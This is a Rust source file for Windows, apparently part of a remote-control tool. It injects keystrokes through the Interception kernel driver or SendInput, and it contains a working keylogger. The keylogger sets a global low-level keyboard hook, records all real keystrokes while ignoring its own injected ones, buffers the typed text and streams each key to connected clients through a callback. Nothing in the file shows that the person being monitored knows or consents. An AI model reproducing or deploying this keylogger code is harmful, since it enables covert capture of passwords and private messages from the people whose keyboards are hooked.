// Keyboard input injection via Interception kernel driver.
// Falls back to SendInput if driver is unavailable.
//
// Keylogger (WH_KEYBOARD_LL) captures real keystrokes and streams them to connected clients.

use anyhow::Result;
use once_cell::sync::Lazy;
use std::sync::atomic::{AtomicBool, AtomicU32, Ordering};
use std::sync::Mutex;
use windows::Win32::Foundation::*;
use windows::Win32::System::Threading::GetCurrentThreadId;
use windows::Win32::UI::Input::KeyboardAndMouse::*;
use windows::Win32::UI::WindowsAndMessaging::*;

use super::interception::{self, KeyStroke, KEY_DOWN, KEY_E0, KEY_UP};

// ── HHOOK Send wrapper ────────────────────────────────────────────────────────
struct HookHandleWrap(HHOOK);
unsafe impl Send for HookHandleWrap {}
unsafe impl Sync for HookHandleWrap {}

type KeylogCallback = Box<dyn Fn(serde_json::Value) + Send + Sync>;

static ACTIVE: AtomicBool = AtomicBool::new(false);
static HOOK_THREAD_ID: AtomicU32 = AtomicU32::new(0);
static KEYLOG_TEXT: Lazy<Mutex<String>> = Lazy::new(|| Mutex::new(String::new()));
static HOOK_HANDLE: Lazy<Mutex<Option<HookHandleWrap>>> = Lazy::new(|| Mutex::new(None));
static KEYLOG_SINK: Lazy<Mutex<Option<KeylogCallback>>> = Lazy::new(|| Mutex::new(None));

pub fn set_keylog_callback<F>(cb: F)
where
    F: Fn(serde_json::Value) + Send + Sync + 'static,
{
    *KEYLOG_SINK.lock().unwrap() = Some(Box::new(cb));
}

fn emit_keylog_event(val: serde_json::Value) {
    if let Ok(guard) = KEYLOG_SINK.lock() {
        if let Some(ref cb) = *guard {
            cb(val);
        }
    }
}

fn vk_to_label(vk: u32, scan: u32) -> Option<String> {
    if vk == VK_BACK.0 as u32 {
        return Some("[BS]".to_string());
    }
    if vk == VK_RETURN.0 as u32 {
        return Some("\n".to_string());
    }
    if vk == VK_TAB.0 as u32 {
        return Some("\t".to_string());
    }
    if vk == VK_SPACE.0 as u32 {
        return Some(" ".to_string());
    }
    unsafe {
        let mut ks = [0u8; 256];
        let _ = GetKeyboardState(&mut ks);
        let mut out = [0u16; 8];
        let rc = ToUnicode(vk, scan, Some(&ks), &mut out, 0);
        if rc > 0 {
            let s = String::from_utf16_lossy(&out[..rc as usize]);
            if !s.is_empty() && !s.chars().all(|c| c.is_control()) {
                return Some(s);
            }
        }
    }
    None
}

unsafe extern "system" fn keyboard_hook_proc(
    code: i32,
    wparam: WPARAM,
    lparam: LPARAM,
) -> LRESULT {
    if code >= 0 && ACTIVE.load(Ordering::Relaxed) {
        let ks = &*(lparam.0 as *const KBDLLHOOKSTRUCT);
        let is_down = wparam.0 as u32 == WM_KEYDOWN || wparam.0 as u32 == WM_SYSKEYDOWN;
        // Skip our own injected events (dwExtraInfo == 0xCAFE) and injected flag (LLKHF_INJECTED = 0x10)
        if is_down && ks.dwExtraInfo != 0xCAFE && (ks.flags.0 & 0x10) == 0 {
            if let Some(key_str) = vk_to_label(ks.vkCode, ks.scanCode) {
                if let Ok(mut buf) = KEYLOG_TEXT.lock() {
                    if key_str == "[BS]" {
                        buf.pop();
                    } else if buf.len() < 32768 {
                        buf.push_str(&key_str);
                    }
                }
                emit_keylog_event(serde_json::json!({
                    "type": "keylog_data",
                    "key": key_str,
                }));
            }
        }
    }
    CallNextHookEx(None, code, wparam, lparam)
}

pub fn start_keylogger() -> Result<()> {
    if ACTIVE.swap(true, Ordering::SeqCst) {
        return Ok(());
    }
    KEYLOG_TEXT.lock().unwrap().clear();
    emit_keylog_event(serde_json::json!({ "type": "keylog_started" }));

    std::thread::spawn(|| unsafe {
        let tid = GetCurrentThreadId();
        HOOK_THREAD_ID.store(tid, Ordering::SeqCst);

        match SetWindowsHookExW(WH_KEYBOARD_LL, Some(keyboard_hook_proc), None, 0) {
            Ok(hook) => {
                *HOOK_HANDLE.lock().unwrap() = Some(HookHandleWrap(hook));
                tracing::info!("[keylog] Hook installed");

                let mut msg = MSG::default();
                while ACTIVE.load(Ordering::Relaxed) {
                    let r = GetMessageW(&mut msg, None, 0, 0);
                    if !r.as_bool() || r.0 == -1 {
                        break;
                    }
                    let _ = TranslateMessage(&msg);
                    DispatchMessageW(&msg);
                }
                if let Some(HookHandleWrap(h)) = HOOK_HANDLE.lock().unwrap().take() {
                    let _ = UnhookWindowsHookEx(h);
                }
                tracing::info!("[keylog] Hook removed");
            }
            Err(e) => {
                tracing::warn!("[keylog] SetWindowsHookExW failed: {}", e);
                ACTIVE.store(false, Ordering::SeqCst);
            }
        }
        HOOK_THREAD_ID.store(0, Ordering::SeqCst);
    });

    Ok(())
}

pub fn stop_keylogger() {
    if !ACTIVE.swap(false, Ordering::SeqCst) {
        return;
    }
    let tid = HOOK_THREAD_ID.load(Ordering::SeqCst);
    if tid != 0 {
        unsafe {
            let _ = PostThreadMessageW(tid, WM_QUIT, WPARAM(0), LPARAM(0));
        }
    }
    let text = KEYLOG_TEXT.lock().unwrap().clone();
    emit_keylog_event(serde_json::json!({
        "type": "keylog_stopped",
        "text": text,
    }));
}

pub fn is_keylogger_active() -> bool {
    ACTIVE.load(Ordering::Relaxed)
}

pub fn get_keylog_buffer() -> String {
    KEYLOG_TEXT.lock().unwrap().clone()
}

// ── Scan code helpers ─────────────────────────────────────────────────────────

fn is_extended(vk: VIRTUAL_KEY) -> bool {
    matches!(
        vk,
        VK_RIGHT
            | VK_LEFT
            | VK_UP
            | VK_DOWN
            | VK_INSERT
            | VK_DELETE
            | VK_HOME
            | VK_END
            | VK_PRIOR
            | VK_NEXT
            | VK_RCONTROL
            | VK_RMENU
            | VK_RWIN
            | VK_DIVIDE
            | VK_NUMLOCK
            | VK_SNAPSHOT
    )
}

fn vk_to_keystroke(vk: VIRTUAL_KEY, is_up: bool) -> KeyStroke {
    let scan = unsafe { MapVirtualKeyW(vk.0 as u32, MAP_VIRTUAL_KEY_TYPE(0)) } as u16;
    let mut state = if is_up { KEY_UP } else { KEY_DOWN };
    if is_extended(vk) {
        state |= KEY_E0;
    }
    KeyStroke {
        code: scan,
        state,
        information: 0,
    }
}

// ── Type text ─────────────────────────────────────────────────────────────────

pub fn type_text(text: &str, speed_factor: f64) -> Result<()> {
    let delay_ms = (30.0 * speed_factor).max(1.0) as u64;

    if interception::is_available() {
        for ch in text.chars() {
            if ch == '\r' {
                continue;
            }
            if ch == '\n' {
                let strokes = [
                    vk_to_keystroke(VK_RETURN, false),
                    vk_to_keystroke(VK_RETURN, true),
                ];
                interception::send_key(&strokes)?;
                std::thread::sleep(std::time::Duration::from_millis(delay_ms));
                continue;
            }
            if ch == '\t' {
                let strokes = [
                    vk_to_keystroke(VK_TAB, false),
                    vk_to_keystroke(VK_TAB, true),
                ];
                interception::send_key(&strokes)?;
                std::thread::sleep(std::time::Duration::from_millis(delay_ms));
                continue;
            }

            let vk_scan = unsafe { VkKeyScanW(ch as u16) };
            if vk_scan == -1i16 {
                // Fallback to SendInput Unicode for unmapped characters
                unsafe {
                    let inputs = [make_unicode_input(ch, false), make_unicode_input(ch, true)];
                    SendInput(&inputs, std::mem::size_of::<INPUT>() as i32);
                }
                std::thread::sleep(std::time::Duration::from_millis(delay_ms));
                continue;
            }

            let vk = VIRTUAL_KEY((vk_scan & 0xFF) as u16);
            let mods = vk_scan >> 8;
            let needs_shift = (mods & 1) != 0;
            let needs_ctrl = (mods & 2) != 0;
            let needs_alt = (mods & 4) != 0;

            let mut strokes: Vec<KeyStroke> = Vec::with_capacity(8);
            if needs_ctrl {
                strokes.push(vk_to_keystroke(VK_CONTROL, false));
            }
            if needs_alt {
                strokes.push(vk_to_keystroke(VK_MENU, false));
            }
            if needs_shift {
                strokes.push(vk_to_keystroke(VK_SHIFT, false));
            }
            strokes.push(vk_to_keystroke(vk, false));
            strokes.push(vk_to_keystroke(vk, true));
            if needs_shift {
                strokes.push(vk_to_keystroke(VK_SHIFT, true));
            }
            if needs_alt {
                strokes.push(vk_to_keystroke(VK_MENU, true));
            }
            if needs_ctrl {
                strokes.push(vk_to_keystroke(VK_CONTROL, true));
            }
            interception::send_key(&strokes)?;
            std::thread::sleep(std::time::Duration::from_millis(delay_ms));
        }
    } else {
        tracing::warn!("[keyboard] Interception unavailable — using SendInput fallback");
        for ch in text.chars() {
            if ch == '\r' {
                continue;
            }
            unsafe {
                let inputs = if ch == '\n' {
                    [make_vk_input(VK_RETURN, false), make_vk_input(VK_RETURN, true)]
                } else {
                    [make_unicode_input(ch, false), make_unicode_input(ch, true)]
                };
                SendInput(&inputs, std::mem::size_of::<INPUT>() as i32);
            }
            std::thread::sleep(std::time::Duration::from_millis(delay_ms));
        }
    }
    Ok(())
}

// ── Key combo ─────────────────────────────────────────────────────────────────

pub fn send_key_combo(combo: &str) -> Result<()> {
    let parts: Vec<&str> = combo.split('+').collect();
    let mut vks: Vec<VIRTUAL_KEY> = Vec::new();

    for part in &parts {
        let vk = match part.to_lowercase().trim() {
            "ctrl" | "control" => VK_CONTROL,
            "alt" => VK_MENU,
            "shift" => VK_SHIFT,
            "win" | "meta" => VK_LWIN,
            "tab" => VK_TAB,
            "enter" | "return" => VK_RETURN,
            "esc" | "escape" => VK_ESCAPE,
            "space" => VK_SPACE,
            "back" | "backspace" => VK_BACK,
            "delete" | "del" => VK_DELETE,
            "insert" | "ins" => VK_INSERT,
            "home" => VK_HOME,
            "end" => VK_END,
            "pgup" | "pageup" => VK_PRIOR,
            "pgdn" | "pagedown" => VK_NEXT,
            "up" => VK_UP,
            "down" => VK_DOWN,
            "left" => VK_LEFT,
            "right" => VK_RIGHT,
            "f1" => VK_F1,
            "f2" => VK_F2,
            "f3" => VK_F3,
            "f4" => VK_F4,
            "f5" => VK_F5,
            "f6" => VK_F6,
            "f7" => VK_F7,
            "f8" => VK_F8,
            "f9" => VK_F9,
            "f10" => VK_F10,
            "f11" => VK_F11,
            "f12" => VK_F12,
            s if s.len() == 1 => {
                let ch = s.chars().next().unwrap();
                let vk_scan = unsafe { VkKeyScanW(ch as u16) };
                if vk_scan != -1i16 {
                    VIRTUAL_KEY((vk_scan & 0xFF) as u16)
                } else {
                    VIRTUAL_KEY(ch.to_ascii_uppercase() as u16)
                }
            }
            _ => continue,
        };
        vks.push(vk);
    }

    if vks.is_empty() {
        return Ok(());
    }

    if interception::is_available() {
        let mut strokes: Vec<KeyStroke> = Vec::new();
        for &vk in &vks {
            strokes.push(vk_to_keystroke(vk, false));
        }
        for &vk in vks.iter().rev() {
            strokes.push(vk_to_keystroke(vk, true));
        }
        interception::send_key(&strokes)?;
    } else {
        tracing::warn!("[keyboard] Interception unavailable — using SendInput fallback");
        unsafe {
            let mut inputs: Vec<INPUT> = vks.iter().map(|&vk| make_vk_input(vk, false)).collect();
            inputs.extend(vks.iter().rev().map(|&vk| make_vk_input(vk, true)));
            SendInput(&inputs, std::mem::size_of::<INPUT>() as i32);
        }
    }
    Ok(())
}

// ── SendInput helpers (fallback only) ────────────────────────────────────────

unsafe fn make_unicode_input(ch: char, key_up: bool) -> INPUT {
    let mut flags = KEYEVENTF_UNICODE;
    if key_up {
        flags |= KEYEVENTF_KEYUP;
    }
    INPUT {
        r#type: INPUT_KEYBOARD,
        Anonymous: INPUT_0 {
            ki: KEYBDINPUT {
                wVk: VIRTUAL_KEY(0),
                wScan: ch as u16,
                dwFlags: flags,
                time: 0,
                dwExtraInfo: 0xCAFE,
            },
        },
    }
}

unsafe fn make_vk_input(vk: VIRTUAL_KEY, key_up: bool) -> INPUT {
    let flags = if key_up {
        KEYEVENTF_KEYUP
    } else {
        KEYBD_EVENT_FLAGS(0)
    };
    INPUT {
        r#type: INPUT_KEYBOARD,
        Anonymous: INPUT_0 {
            ki: KEYBDINPUT {
                wVk: vk,
                wScan: 0,
                dwFlags: flags,
                time: 0,
                dwExtraInfo: 0xCAFE,
            },
        },
    }
}
